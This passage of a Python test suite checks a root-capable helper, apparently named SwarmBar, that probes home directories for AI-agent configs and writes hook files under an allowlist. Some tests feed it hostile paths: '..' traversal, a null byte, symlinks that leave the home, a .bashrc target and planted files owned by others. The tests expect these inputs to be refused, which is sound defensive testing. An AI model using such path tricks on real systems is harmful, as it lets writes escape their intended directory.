        self.assertEqual(result["installed"][self.home], [])
        self.assertEqual(result["installed_unknown"][self.home], ["kimi"])

    def refused_home_setup(self):
        """Two homes from the passwd file, one of them writable by anyone,
        found the way root finds them, without the test override."""
        good = os.path.join(self.root, "home", "u")
        bad = os.path.join(self.root, "home", "w")
        stray = os.path.join(self.root, "home", "lost+found")
        for path in (bad, stray):
            os.makedirs(path)
        os.chmod(bad, 0o777)
        self.addCleanup(os.chmod, bad, 0o755)
        uid, gid = os.getuid(), os.getgid()
        entry = lambda name, home: mock.Mock(pw_name=name, pw_uid=uid, pw_gid=gid, pw_dir=home)
        entries = {good: entry("u", good), bad: entry("w", bad)}
        patches = [
            mock.patch.dict(os.environ, {}, clear=False),
            mock.patch.object(helper, "home_candidates", return_value=[good, bad, stray]),
            mock.patch("pwd.getpwall", return_value=list(entries.values())),
            mock.patch("pwd.getpwuid", side_effect=lambda u: entries[good]),
        ]
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)
        os.environ.pop("SWARMBAR_HELPER_HOMES", None)
        return good, bad

    def test_a_refused_home_is_named_not_dropped(self):
        good, bad = self.refused_home_setup()
        warnings, omitted = [], []
        homes = helper.home_entries(warnings, omitted)
        self.assertEqual([h["path"] for h in homes], [good])
        self.assertEqual(len([w for w in warnings if bad in w]), 1, warnings)
        self.assertEqual([o["path"] for o in omitted], [bad])
        self.assertIn("write", omitted[0]["reason"])
        # A directory that is nobody's home is not one SwarmBar left out.
        self.assertFalse(any("lost+found" in w for w in warnings))

    def test_a_refused_home_shows_in_the_snapshot_and_probe(self):
        good, bad = self.refused_home_setup()
        with mock.patch.object(helper, "run_command", FakeRunner(ps="")):
            result = helper.snapshot()
        self.assertIn(bad, [o["path"] for o in result["omitted"]])
        self.assertTrue(any(bad in w for w in result["warnings"]), result["warnings"])
        self.assertTrue(any(bad in w for w in self.probe()["warnings"]))

    def test_a_renamed_home_and_the_link_left_behind_are_one_home(self):
        # Taken for two, both of the one account, most of its sessions were
        # listed twice and two hubs served the one hook socket. Where the
        # names differ only in case they are one directory on the Mac, which
        # took them for two accounts sharing it and read neither.
        self.populate()
        link = os.path.join(self.root, "home", "old")
        os.symlink(self.home, link)
        owner = mock.Mock(pw_name="u", pw_uid=os.getuid(), pw_gid=os.getgid(), pw_dir=self.home)
        with mock.patch.dict(os.environ, {}), \
                mock.patch.object(helper, "home_candidates", return_value=[link, self.home]), \
                mock.patch("pwd.getpwall", return_value=[owner]), \
                mock.patch("pwd.getpwuid", return_value=owner), \
                mock.patch.object(helper, "run_command", FakeRunner(ps="")):
            os.environ.pop("SWARMBAR_HELPER_HOMES")
            result = helper.snapshot()
            hubs = helper.hook_homes()
            probed = helper.probe()
        self.assertEqual([home["path"] for home in result["homes"]], [self.home])
        self.assertEqual(sorted(record["path"] for record in result["files"]), [
            os.path.join(self.home, ".claude/projects/-home-u-work/s1.jsonl"),
            os.path.join(self.home, ".codex/sessions/2026/01/01/rollout-a.jsonl")])
        self.assertEqual(result["omitted"], [])
        self.assertEqual(hubs, [self.home])
        self.assertEqual([home["path"] for home in probed["homes"]], [self.home])

    def test_probe_hashes_itself_only_when_run_from_a_file(self):
        script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        with open(script, "rb") as handle:
            digest = hashlib.sha256(handle.read()).hexdigest()
        self.assertEqual(self.probe()["self_sha256"], digest)
        with mock.patch.object(helper, "__file__", "<stdin>"):
            self.assertIsNone(self.probe()["self_sha256"])

    def test_failed_probe_names_its_python(self):
        out = io.StringIO()
        with mock.patch.object(helper, "probe", side_effect=RuntimeError("boom")), \
                mock.patch.object(sys, "stdout", out):
            helper.probe_main()
        result = json.loads(out.getvalue())
        self.assertFalse(result["ok"])
        self.assertEqual(result["python"], helper.platform.python_version())
        self.assertIn("boom", result["error"])

    def test_probe_refuses_configs_not_the_home_owners_own(self):
        open_dir = self.put(".kimi-code/config.toml", "[hooks]\n")
        os.chmod(os.path.dirname(open_dir), 0o777)
        outside = os.path.join(self.root, "planted.json")
        with open(outside, "w") as handle:
            handle.write("PLANTED-BYTES\n")
        os.makedirs(os.path.join(self.home, ".config", "opencode"))
        os.symlink(outside, os.path.join(self.home, ".config", "opencode", "opencode.json"))
        theirs = os.lstat(self.put(".bearcode/config.toml", "PLANTED-BYTES\n")).st_ino

        def owned_by_another(look):
            def call(*args, **kwargs):
                info = look(*args, **kwargs)
                if info.st_ino != theirs:
                    return info
                values = list(tuple(info))
                values[4] = info.st_uid + 1
                return os.stat_result(values)
            return call
        with mock.patch.object(os, "lstat", owned_by_another(os.lstat)), \
                mock.patch.object(os, "fstat", owned_by_another(os.fstat)):
            result = self.probe()
        by_tool = dict((c["tool"], c) for c in result["configs"][self.home])
        for tool in ("kimi", "opencode", "bearcode"):
            self.assertIsNone(by_tool[tool]["sha256"], tool)
            self.assertIsNone(by_tool[tool]["text"], tool)
        self.assertEqual(sum("refusing" in w for w in result["warnings"]), 3, result["warnings"])
        self.assertNotIn("PLANTED", json.dumps(result["configs"]))

    def test_bridge_check_refuses_a_config_that_is_not_the_owners_own(self):
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        outside = os.path.join(self.root, "planted.toml")
        with open(outside, "w") as handle:
            handle.write('command = "swarmbar-remote-kimi-hook.sh"\n')
        os.makedirs(os.path.join(self.home, ".kimi-code"))
        os.symlink(outside, os.path.join(self.home, ".kimi-code", "config.toml"))
        real_open = open
        opened = []

        def watching(name, *args, **kwargs):
            opened.append(os.path.realpath(name) if isinstance(name, str) else name)
            return real_open(name, *args, **kwargs)
        with mock.patch("builtins.open", side_effect=watching):
            result = self.probe()
        self.assertNotIn(os.path.realpath(outside), opened)
        self.assertEqual(result["installed"][self.home], [])
        self.assertEqual(result["installed_unknown"][self.home], ["kimi"])
        self.assertTrue(any("cannot tell whether kimi" in w for w in result["warnings"]),
                        result["warnings"])

    def test_allowed_patterns(self):
        self.assertEqual(helper.ALLOWED, (
            ".claude*/settings.json",
            ".kimi-code/config.toml",
            ".bearcode/config.toml",
            ".config/opencode/opencode.json",
            ".config/opencode/opencode.jsonc",
            ".config/opencode/plugins/swarmbar-remote.js",
            ".swarmbar/swarmbar-remote-hook.sh",
            ".swarmbar/swarmbar-remote-kimi-hook.sh",
        ))


class OthersProbeTests(ProbeTests):
    """All of it again for a home that is another user's, where the same is
    found out by descriptor and never past the home."""

    def setUp(self):
        ProbeTests.setUp(self)
        others = mock.patch.object(helper, "cross_user", return_value=os.geteuid())
        others.start()
        self.addCleanup(others.stop)
        self.real = os.path.realpath(self.home)

    def linked_out(self, outside):
        """The home with a link out of it wherever the probe looks, and all
        but its own names in `outside`."""
        for name, target in ((".claude", ""), (".claude-a/projects", "projects"), (".kimi-code", "./"),
                             (".claude-a/settings.json" + helper.BACKUP_SUFFIX, "settings.json"),
                             (".claude-b/settings.json", "b.json"), (".bearcode/config.toml", "bear.toml"),
                             (".config", ""), (".local/share", ""), (".codex", ""), (".grok", "x"),
                             (".gemini/antigravity-cli", ""), (".swarmbar", "")):
            link = os.path.join(self.home, name)
            os.makedirs(os.path.dirname(link), exist_ok=True)
            os.symlink(os.path.join(outside, target), link)
        os.makedirs(os.path.join(self.home, ".claude-b", "projects"))
        self.put(".claude-a/settings.json", "swarmbar-remote\n")

    def fill(self, outside):
        for name in ("projects", "opencode/plugins"):
            os.makedirs(os.path.join(outside, name))
        for name in ("settings.json", "b.json", "config.toml", "bear.toml", "opencode/opencode.json",
                     "opencode/plugins/swarmbar-remote.js", "swarmbar-helper", "swarmbar-remote-hook.sh",
                     "swarmbar-remote-kimi-hook.sh"):
            with open(os.path.join(outside, name), "w") as handle:
                handle.write("swarmbar-remote\n")

    def test_nothing_that_a_link_leads_out_to_is_touched(self):
        # A mount that has stalled, say: root waited there, and the host
        # could be neither set up nor checked.
        outside = os.path.join(os.path.realpath(self.root), "outside")
        self.fill(outside)
        self.linked_out(outside)
        with Touched() as touched:
            result = self.probe()
        self.assertEqual(touched.under(outside), [])
        # The Mac tells by its path that a config is not this home's, and
        # that is where the link says.
        self.assertEqual([(c["tool"], os.path.relpath(c["path"], outside), c["sha256"], c["ino"])
                          for c in result["configs"][self.home] if not c["path"].startswith(self.real)],
                         [("claude", "settings.json", None, None), ("claude", "b.json", None, None),
                          ("kimi", "config.toml", None, None), ("bearcode", "bear.toml", None, None),
                          ("opencode", "opencode/opencode.json", None, None),
                          ("opencode", "opencode/opencode.jsonc", None, None)])
        self.assertEqual(result["claude_dirs"][self.home], [
            {"path": os.path.join(self.real, ".claude-a"), "settings": "present"},
            {"path": os.path.join(self.real, ".claude-b"), "settings": "unreadable"}])

    def test_what_a_link_leads_out_to_reads_the_same_whatever_it_is(self):
        outside = os.path.join(self.root, "outside")
        self.linked_out(outside)
        replies = []
        for step in (lambda: None, lambda: self.fill(outside), lambda: shutil.rmtree(outside),
                     lambda: open(outside, "w").close()):
            step()
            replies.append(self.probe())
        for reply in replies[1:]:
            self.assertEqual(reply, replies[0])
        # Could not tell, and never that there is nothing there.
        self.assertEqual(replies[0]["installed"][self.home], [])
        self.assertEqual(replies[0]["installed_unknown"][self.home], ["claude", "kimi", "bearcode", "opencode"])
        self.assertTrue(all(b.get("unreadable") for b in replies[0]["bridges"][self.home]))
        self.assertEqual(replies[0]["tools"][self.home], ["claude", "bearcode"])

    def about_claude(self):
        """(whether it is used here, set up, not to be told), by the probe."""
        result = self.probe()
        return tuple("claude" in result[key][self.home] for key in ("tools", "installed", "installed_unknown"))

    def test_a_profile_that_is_not_the_homes_own_decides_nothing(self):
        # One link out of the home was enough when named like a profile, to a
        # log folder, a file or nothing at all: a host with all set up read
        # as one whose config cannot be read, for good, since neither
        # checking again nor setting up could change what lies out there.
        self.addCleanup(forget_snapshots)
        mine = self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude/settings.json", '"swarmbar-remote-hook.sh"\n')
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        self.assertEqual(self.about_claude(), (True, True, False))
        outside = os.path.join(self.root, "outside")
        for name in ("logs", "profile/projects/p"):
            os.makedirs(os.path.join(outside, name))
        for name in ("env", "profile/projects/p/t.jsonl"):
            with open(os.path.join(outside, name), "w") as handle:
                handle.write("{}\n")
        for name, target in ((".claude-logs", "logs"), (".claude.env", "env"), (".claude-gone", "nothing"),
                             (".claude-shared", "profile")):
            os.symlink(os.path.join(outside, target), os.path.join(self.home, name))
            self.assertEqual(self.about_claude(), (True, True, False), name)
        # Nor does a directory in the home that somebody else owns.
        os.makedirs(os.path.join(self.home, ".claude-theirs", "projects"))
        theirs = os.stat(os.path.join(self.home, ".claude-theirs")).st_ino

        def anothers(look):
            def call(*args, **kwargs):
                info = look(*args, **kwargs)
                return info if info.st_ino != theirs else os.stat_result(
                    list(tuple(info))[:4] + [info.st_uid + 1] + list(tuple(info))[5:])
            return call
        with mock.patch.object(os, "stat", anothers(os.stat)), mock.patch.object(os, "fstat", anothers(os.fstat)):
            result = self.probe()
            self.assertEqual(self.about_claude(), (True, True, False))
            # Each is named. Setup may not write to any, and no session of
            # one is listed, so none is without its approvals.
            for name in (".claude-logs", ".claude.env", ".claude-gone", ".claude-shared", ".claude-theirs"):
                path = os.path.join(self.home, name)
                self.assertTrue([w for w in result["warnings"] if w.startswith("skipped") and w.endswith(path)], name)
                self.assertIsNone(helper.allowed_target(os.path.join(path, "settings.json")), name)
            with mock.patch.object(helper, "run_command", FakeRunner(ps="")):
                self.assertEqual([item["path"] for item in helper.snapshot()["files"]], [mine])

    def test_every_profile_that_may_be_the_homes_own_still_decides(self):
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude/settings.json", '"swarmbar-remote-hook.sh"\n')
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        os.symlink(self.root, os.path.join(self.home, ".claude-out"))
        # Where one leads cannot be told.
        os.symlink(".claude-loop", os.path.join(self.home, ".claude-loop"))
        self.assertEqual(self.about_claude(), (True, False, True))
        os.remove(os.path.join(self.home, ".claude-loop"))
        # It is the home's, though its sessions may be elsewhere.
        os.makedirs(os.path.join(self.home, ".claude-work"))
        os.symlink(self.root, os.path.join(self.home, ".claude-work", "projects"))
        self.assertEqual(self.about_claude(), (True, False, False))
        # It is, and its settings are not.
        os.symlink(os.path.join(self.root, "settings"), os.path.join(self.home, ".claude-work", "settings.json"))
        self.assertEqual(self.about_claude(), (True, False, True))
        os.remove(os.path.join(self.home, ".claude-work", "settings.json"))
        self.put(".claude-work/settings.json", '"swarmbar-remote-hook.sh"\n')
        self.assertEqual(self.about_claude(), (True, True, False))
        # With none of its own there is nothing here to set up.
        for name in (".claude", ".claude-work"):
            shutil.rmtree(os.path.join(self.home, name))
        self.assertEqual(self.about_claude(), (False, False, False))


class ProbeTimeTests(unittest.TestCase):
    """However long one home takes to look at, the probe is over while the
    Mac still waits, every other home is whole, and nothing that there was no
    time for reads as not there."""

    MAC_SECONDS = 20

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-probe-time-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.now = [1000.0]
        self.looks = collections.Counter()
        # How long a look takes, by home.
        self.slow = {}
        patches = [mock.patch.object(helper.time, "monotonic", lambda: self.now[0]),
                   mock.patch.object(helper, "run_command", FakeRunner(ps=""))]
        for name in ("look_for_profiles", "look_where", "look_at", "look_into"):
            patches.append(mock.patch.object(helper.HomeLook, name, self.slowed(name)))
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)

    def slowed(self, name):
        real = getattr(helper.HomeLook, name)

        def look(its, path):
            self.looks[name, path] += 1
            self.now[0] += self.slow.get(its.home, 0)
            return real(its, path)
        look.__name__ = name
        return look

    def homes(self, *names):
        """These homes, each with every tool, two profiles and all set up."""
        paths = [os.path.join(self.base, name) for name in names]
        for home in paths:
            for relative in (".codex", ".grok", ".gemini/antigravity-cli", ".local/share/opencode",
                             ".claude/projects", ".claude-work/projects"):
                os.makedirs(os.path.join(home, relative))
            for relative in (".claude/settings.json", ".claude-work/settings.json") + helper.ALLOWED[1:5]:
                for path in (relative, relative + helper.BACKUP_SUFFIX):
                    self.put(os.path.join(home, path), "%s swarmbar-remote\n" % path)
            for relative in helper.BRIDGE_PATHS + (helper.USER_HELPER, ".claude.json"):
                self.put(os.path.join(home, relative), relative)
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(paths)})
        env.start()
        self.addCleanup(env.stop)
        return paths

    def put(self, path, text):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)

    def probe(self):
        """(result, seconds of the clock it took)"""
        began = self.now[0]
        self.looks.clear()
        return helper.probe(), self.now[0] - began

    def said(self, result, home):
        """All that a probe says of one home."""
        tables = dict((key, value[home]) for key, value in result.items()
                      if isinstance(value, dict) and home in value)
        self.assertEqual(len(tables), 7)
        return dict(tables, helper=[each for each in result["helper"] if each["path"].startswith(home + "/")])

    def modes(self):
        """For the homes of this process's own user, and of another."""
        return (mock.patch.object(helper, "cross_user", return_value=owner) for owner in (None, os.geteuid()))

    def test_a_slow_home_costs_no_other_home_its_look(self):
        homes = self.homes("a", "b", "c", "d")
        self.assertLess(helper.PROBE_SECONDS + helper.SUDO_SECONDS, self.MAC_SECONDS - 1)
        for mode in self.modes():
            with mode:
                self.slow = {}
                whole, took = self.probe()
                self.assertEqual((took, whole["warnings"]), (0, []))
                for slow in homes:
                    self.slow = {slow: 0.7}
                    result, took = self.probe()
                    self.assertLessEqual(took, helper.PROBE_HOMES_SECONDS + 0.7)
                    self.assertEqual([home["path"] for home in result["homes"]], homes)
                    self.assertEqual([w for w in result["warnings"] if "out of time" in w],
                                     ["home %s only partly looked at, and the rest reads as could not tell: "
                                      "out of time" % slow])
                    for home in homes:
                        self.assertEqual(self.said(result, home) == self.said(whole, home), home != slow)

    def test_a_home_goes_on_with_the_time_that_the_others_leave(self):
        # Cut at an even part of it, an honest home on a slow disk was never
        # whole however little the rest had needed, and there is no next time
        # for it to come first.
        homes = self.homes("a", "b", "c", "d", "e")
        for mode in self.modes():
            with mode:
                self.slow = {}
                whole, _ = self.probe()
                needs = sum(1 for _, path in self.looks if path.startswith(homes[0] + "/"))
                self.slow = {homes[0]: 0.9 * helper.PROBE_HOMES_SECONDS / needs}
                result, took = self.probe()
                self.assertGreater(took, 0.8 * helper.PROBE_HOMES_SECONDS)
                self.assertEqual(result, whole)
                # Nor is anything looked at twice for it, but for the file
                # that it was reading when its first turn ended.
                self.assertLessEqual(sum(self.looks.values()) - len(self.looks), 1)

    def test_homes_that_take_all_they_get_leave_the_last_its_part(self):
        homes = self.homes(*["h%02d" % index for index in range(20)])
        whole, _ = self.probe()
        self.slow = dict((home, 0.3) for home in homes[:-1])
        result, took = self.probe()
        self.assertLessEqual(took, helper.PROBE_HOMES_SECONDS + 0.3 * len(homes))
        self.assertEqual(self.said(result, homes[-1]), self.said(whole, homes[-1]))
        self.assertEqual(sum("out of time" in w for w in result["warnings"]), len(homes) - 1)

    def test_the_homes_have_what_the_processes_leave(self):
        home, _ = self.homes("a", "b")
        self.slow = {home: 0.1}

        def processes(*args, **kwargs):
            self.now[0] += 9
            return []
        with mock.patch.object(helper, "agent_processes", processes):
            result, took = self.probe()
        self.assertLessEqual(took, helper.PROBE_SECONDS + 0.1)
        self.assertGreater(took, helper.PROBE_SECONDS - 0.2)

    def assert_nothing_is_missed(self, said, truth, fits):
        """That what a probe cut short said of a home plans no file over one
        that is there, and leaves none behind on Undo that names a file which
        Undo takes away."""
        self.assertTrue(set(truth["tools"]) <= set(said["tools"]), fits)
        told = set(said["installed"]) | set(said["installed_unknown"])
        self.assertTrue(set(said["installed"]) <= set(truth["installed"]) <= told, fits)
        sums = dict((entry["path"], entry["sha256"]) for entry in truth["configs"] + truth["bridges"])
        for entry in said["configs"] + said["bridges"]:
            self.assertIn(entry["sha256"], (None, sums.get(entry["path"])), (fits, entry))
            self.assertNotIn(".claude.json", entry["path"])
        for entry in said["bridges"]:
            self.assertTrue(entry["sha256"] or entry.get("unreadable"), (fits, entry))
        for entry in truth["configs"]:
            # Listed, or stood for by another of its tool's that could not be
            # read.
            mine = [each for each in said["configs"] if each["tool"] == entry["tool"]]
            self.assertTrue([each for each in mine if entry["path"] == each["path"] or each["sha256"] is None],
                            (fits, entry["path"]))
        settings = dict((entry["path"], entry["settings"]) for entry in truth["claude_dirs"])
        for entry in said["claude_dirs"]:
            self.assertIn(entry["settings"], ("unreadable", settings[entry["path"]]), fits)

    def test_what_there_was_no_time_for_never_reads_as_not_there(self):
        # Wherever the time ends.
        home, _ = self.homes("a", "b")
        shutil.rmtree(os.path.join(home, ".bearcode"))
        self.put(os.path.join(home, ".config/opencode/opencode.json"), "{}\n")
        bare = os.path.join(home, ".claude-xyz", "projects")
        for mode, installed in zip(list(self.modes()) * 2, (["claude", "kimi", "opencode"],) * 2
                                   + (["kimi", "opencode"],) * 2):
            if "claude" not in installed:
                os.makedirs(bare, exist_ok=True)
            with mode:
                self.slow = {}
                truth = self.said(self.probe()[0], home)
                self.assertEqual((truth["installed"], truth["installed_unknown"]), (installed, []))
                looks = sum(1 for _, path in self.looks if (path + "/").startswith(home + "/"))
                whole = 0
                for fits in range(looks + 3):
                    # So many looks in all, half of them in the first turn,
                    # and one or two for what that was cut in.
                    self.slow = {home: helper.PROBE_HOMES_SECONDS / (fits + 0.5)}
                    result, _ = self.probe()
                    said = self.said(result, home)
                    cut = any("out of time" in warning for warning in result["warnings"])
                    self.assertEqual(said == truth, not cut, fits)
                    self.assert_nothing_is_missed(said, truth, fits)
                    whole += not cut
                self.assertGreater(whole, 0)
                self.assertGreater(looks, 2 * whole)

    def test_a_read_ends_with_the_time_for_its_home(self):
        # 32 profiles of 16 MB files that take no disk took root as long as
        # it takes to read a gigabyte, for one account of however many.
        home, other = self.homes("a", "b")
        block = helper.PROBE_READ_BLOCK
        with open(os.path.join(home, ".kimi-code", "config.toml"), "r+b") as handle:
            handle.truncate(helper.PROBE_READ_MAX)
        real, blocks = helper.bounded_digest, []

        def reading(handle, limit=None, over=None):
            def passing():
                if os.fstat(handle.fileno()).st_size == helper.PROBE_READ_MAX:
                    self.now[0] += 1
                    blocks.append(1)
                return over is not None and over()
            return real(handle, limit, passing)
        with mock.patch.object(helper, "bounded_digest", reading):
            result, took = self.probe()
        self.assertLess(len(blocks), 2 * helper.PROBE_READ_MAX // block)
        self.assertLessEqual(took, helper.PROBE_HOMES_SECONDS + 2)
        config = [c for c in result["configs"][home] if c["tool"] == "kimi"][0]
        self.assertEqual((config["sha256"], config["text"]), (None, None))
        self.assertIn("kimi", result["installed_unknown"][home])
        self.assertIn("kimi", result["installed"][other])

    def test_a_home_that_waits_for_its_turn_holds_no_more_than_the_reply_has_room_for(self):
        home, _ = self.homes("a", "b")
        whole, _ = self.probe()
        # Cut in its first turn, half of the time, after some of its reads.
        needs = sum(1 for _, path in self.looks if path.startswith(home + "/"))
        self.slow = {home: 0.9 * helper.PROBE_HOMES_SECONDS / needs}
        for room, again in ((helper.PROBE_TEXT_PER_HOME, False), (60, True)):
            held, real = [], helper.HomeLook.turn

            @contextlib.contextmanager
            def turn(look, seconds, last):
                try:
                    with real(look, seconds, last):
                        yield
                finally:
                    held.append(sum(len(found.data or b"") for found in look.found.values()
                                    if isinstance(found, helper.Contents)))
            with mock.patch.object(helper, "PROBE_TEXT_PER_HOME", room), \
                    mock.patch.object(helper.HomeLook, "turn", turn):
                result, _ = self.probe()
            self.assertEqual(len(held), 3)
            self.assertLessEqual(held[0], room)
            # More than the one read that it was cut in.
            self.assertEqual(sum(self.looks.values()) - len(self.looks) > 1, again)
            self.assertEqual(result == whole, not again)

    def test_a_home_whose_look_raises_is_left_out_and_named(self):
        home, other = self.homes("a", "b")
        whole, _ = self.probe()
        real = helper.HomeLook.read

        def read(look, where):
            if look.home == home:
                raise RuntimeError("hostile tree")
            return real(look, where)
        with mock.patch.object(helper.HomeLook, "read", read):
            result, _ = self.probe()
        self.assertEqual([each["path"] for each in result["homes"]], [other])
        self.assertEqual(result["warnings"], ["home %s not looked at: RuntimeError" % home])
        self.assertEqual(self.said(result, other), self.said(whole, other))
        self.assertFalse([key for key, value in result.items() if isinstance(value, dict) and home in value])


def sha(text):
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def encoded(text):
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def apply_blob(operations, raw=False):
    """What the Mac puts on the apply command line: zlib, or the raw deflate
    that Foundation's .zlib produces, then base64."""
    data = json.dumps(operations).encode("utf-8")
    if raw:
        packer = zlib.compressobj(9, zlib.DEFLATED, -15)
        packed = packer.compress(data) + packer.flush()
    else:
        packed = zlib.compress(data)
    return base64.b64encode(packed).decode("ascii")


class OwnerWritableTests(unittest.TestCase):
    """only_owner_can_write: group write is the owner's own only through a
    user-private group, and other write never is."""

    UID, GID = 4100, 4100

    def info(self, mode, gid=None):
        values = [stat.S_IFDIR | mode, 1, 1, 2, self.UID, self.GID if gid is None else gid,
                  0, 0, 0, 0]
        return os.stat_result(values)

    def users(self, members=(), others=()):
        owner = mock.Mock(pw_name="u", pw_uid=self.UID, pw_gid=self.GID)
        group = mock.Mock(gr_mem=list(members))
        everyone = [owner] + [mock.Mock(pw_name=name, pw_uid=uid, pw_gid=gid)
                              for name, uid, gid in others]
        return (mock.patch("pwd.getpwuid", return_value=owner),
                mock.patch("pwd.getpwall", return_value=everyone),
                mock.patch("grp.getgrgid", return_value=group))

    def check(self, info, **users):
        patches = self.users(**users)
        with patches[0], patches[1], patches[2]:
            return helper.only_owner_can_write(info)

    def test_user_private_group_775_passes(self):
        self.assertTrue(self.check(self.info(0o775)))
        self.assertTrue(self.check(self.info(0o775), members=["u"]))
        self.assertTrue(self.check(self.info(0o755), members=["v"]))

    def test_group_with_another_member_is_refused(self):
        self.assertFalse(self.check(self.info(0o775), members=["u", "v"]))

    def test_another_users_primary_group_is_refused(self):
        self.assertFalse(self.check(self.info(0o775), others=[("v", 4200, self.GID)]))
        # Nor a group that is not the owner's primary one at all.
        self.assertFalse(self.check(self.info(0o775, gid=4300)))

    def test_other_writable_is_always_refused(self):
        self.assertFalse(self.check(self.info(0o1777)))
        self.assertFalse(self.check(self.info(0o757)))

    def test_upg_directories_pass_everywhere_the_rule_applies(self):
        # A real 775 tree under this user's own group, as Ubuntu's umask
        # 002 makes it: home rule, write walk and probe read all accept it
        # once the group reads as private, and refuse it when it does not.
        root = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbu-"))
        self.addCleanup(shutil.rmtree, root, True)
        home = os.path.join(root, "u")
        config = os.path.join(home, ".kimi-code", "config.toml")
        os.makedirs(os.path.dirname(config))
        with open(config, "w") as handle:
            handle.write("old\n")
        for directory in (home, os.path.dirname(config)):
            os.chmod(directory, 0o775)
        info = os.stat(home)
        owner = mock.Mock(pw_name="u", pw_uid=info.st_uid, pw_gid=info.st_gid, pw_dir=home)
        for members, ok in (([], True), (["someone"], False)):
            with mock.patch("pwd.getpwuid", return_value=owner), \
                    mock.patch("pwd.getpwall", return_value=[owner]), \
                    mock.patch("grp.getgrgid", return_value=mock.Mock(gr_mem=members)), \
                    mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": home}):
                self.assertEqual(helper.owned_home(home), ok)
                warnings = []
                configs = helper.home_configs(look_at(self, home), warnings)
                self.assertEqual(configs[0]["sha256"] is not None, ok, warnings)
                result = helper.write_file({"path": config, "content_b64": encoded("new\n"),
                                            "expect_sha256": sha("old\n"), "mode": 0o644})
                self.assertEqual(result["ok"], ok, result)
        with open(config) as handle:
            self.assertEqual(handle.read(), "new\n")


class SetupWriteTests(unittest.TestCase):
    """write_file and remove_file: the allowlist, the precondition hash, the
    one-time backup, writes in place and restore on failure."""

    def setUp(self):
        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbw-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.home = os.path.join(self.root, "u")
        os.makedirs(self.home)
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        env.start()
        self.addCleanup(env.stop)

    def put(self, relative, text, mode=0o644):
        path = os.path.join(self.home, relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)
        os.chmod(path, mode)
        return path

    def read(self, path):
        with open(path) as handle:
            return handle.read()

    def write(self, path, text, expect, mode=0o644):
        return helper.write_file({"path": path, "content_b64": encoded(text),
                                  "expect_sha256": expect, "mode": mode})

    def test_write_refused_when_hash_differs(self):
        path = self.put(".claude/settings.json", '{"a": 1}\n')
        self.assertEqual(self.write(path, "{}\n", sha("something else")),
                         {"ok": False, "error": "changed"})
        # A file that is there when the plan expected none is changed too.
        self.assertEqual(self.write(path, "{}\n", "absent"), {"ok": False, "error": "changed"})
        self.assertEqual(self.read(path), '{"a": 1}\n')
        self.assertFalse(os.path.lexists(path + ".backup-swarmbar"))
        # And a file that is missing when the plan expected one.
        missing = os.path.join(self.home, ".kimi-code", "config.toml")
        self.assertEqual(self.write(missing, "x\n", sha("x\n")), {"ok": False, "error": "changed"})
        self.assertFalse(os.path.lexists(missing))

    def test_write_refused_outside_allowlist(self):
        refused = {"ok": False, "error": "not allowed"}
        settings = self.put(".claude/settings.json", "{}\n")
        # A ".." component, even one that resolves back onto an allowed file.
        dotted = os.path.join(self.home, ".claude", "..", ".claude", "settings.json")
        self.assertEqual(self.write(dotted, "x\n", sha("{}\n")), refused)
        # A symlink whose target leaves the home.
        outside = os.path.join(self.root, "outside.toml")
        with open(outside, "w") as handle:
            handle.write("keep\n")
        os.makedirs(os.path.join(self.home, ".kimi-code"))
        linked = os.path.join(self.home, ".kimi-code", "config.toml")
        os.symlink(outside, linked)
        self.assertEqual(self.write(linked, "x\n", sha("keep\n")), refused)
        self.assertEqual(self.read(outside), "keep\n")
        # Files the list does not name, in a home and out of one.
        bashrc = self.put(".bashrc", "keep\n")
        self.assertEqual(self.write(bashrc, "x\n", sha("keep\n")), refused)
        stray = os.path.join(self.root, ".claude", "settings.json")
        self.assertEqual(self.write(stray, "x\n", "absent"), refused)
        self.assertFalse(os.path.lexists(stray))
        for bad in ("relative/.claude/settings.json", settings + "\x00", "", None, 7):
            self.assertFalse(helper.write_file({"path": bad, "content_b64": encoded("x"),
                                                "expect_sha256": "absent", "mode": 0o644})["ok"])
        self.assertEqual(self.read(settings), "{}\n")
        self.assertEqual(self.read(bashrc), "keep\n")

    def test_symlink_inside_the_home_resolves_to_its_target(self):
        # A second profile linked to the first writes the shared file once.
        shared = self.put(".claude-work/settings.json", "{}\n")
        os.symlink(os.path.join(self.home, ".claude-work"), os.path.join(self.home, ".claude"))
        self.assertEqual(helper.allowed_target(os.path.join(self.home, ".claude", "settings.json")),
                         (self.home, shared))

    def foreign(self):
        return mock.patch.object(helper, "cross_user", return_value=os.geteuid())

    def test_what_a_link_leads_to_outside_the_home_is_not_touched(self):
        # Root looked at all of it before it said no. Where a link leads is
        # its owner's to choose, and behind a mount that has stalled the
        # look never ends, for a request that everybody else's wait on.
        outside = os.path.join(self.root, "outside")
        os.makedirs(os.path.join(outside, "x"))
        for name in ("settings.json", "config.toml", "x/swarmbar-remote.js"):
            with open(os.path.join(outside, name), "w") as handle:
                handle.write("theirs\n")
        os.makedirs(os.path.join(self.home, ".config", "opencode"))
        for name, target in ((".claude", outside), (".claude-up", "../outside"), ("hop", outside),
                             (".swarmbar", "hop"), (".kimi-code", "hop/../../outside"),
                             (".bearcode", os.path.join(outside, "nothing")),
                             (".config/opencode/opencode.json", os.path.join(outside, "settings.json")),
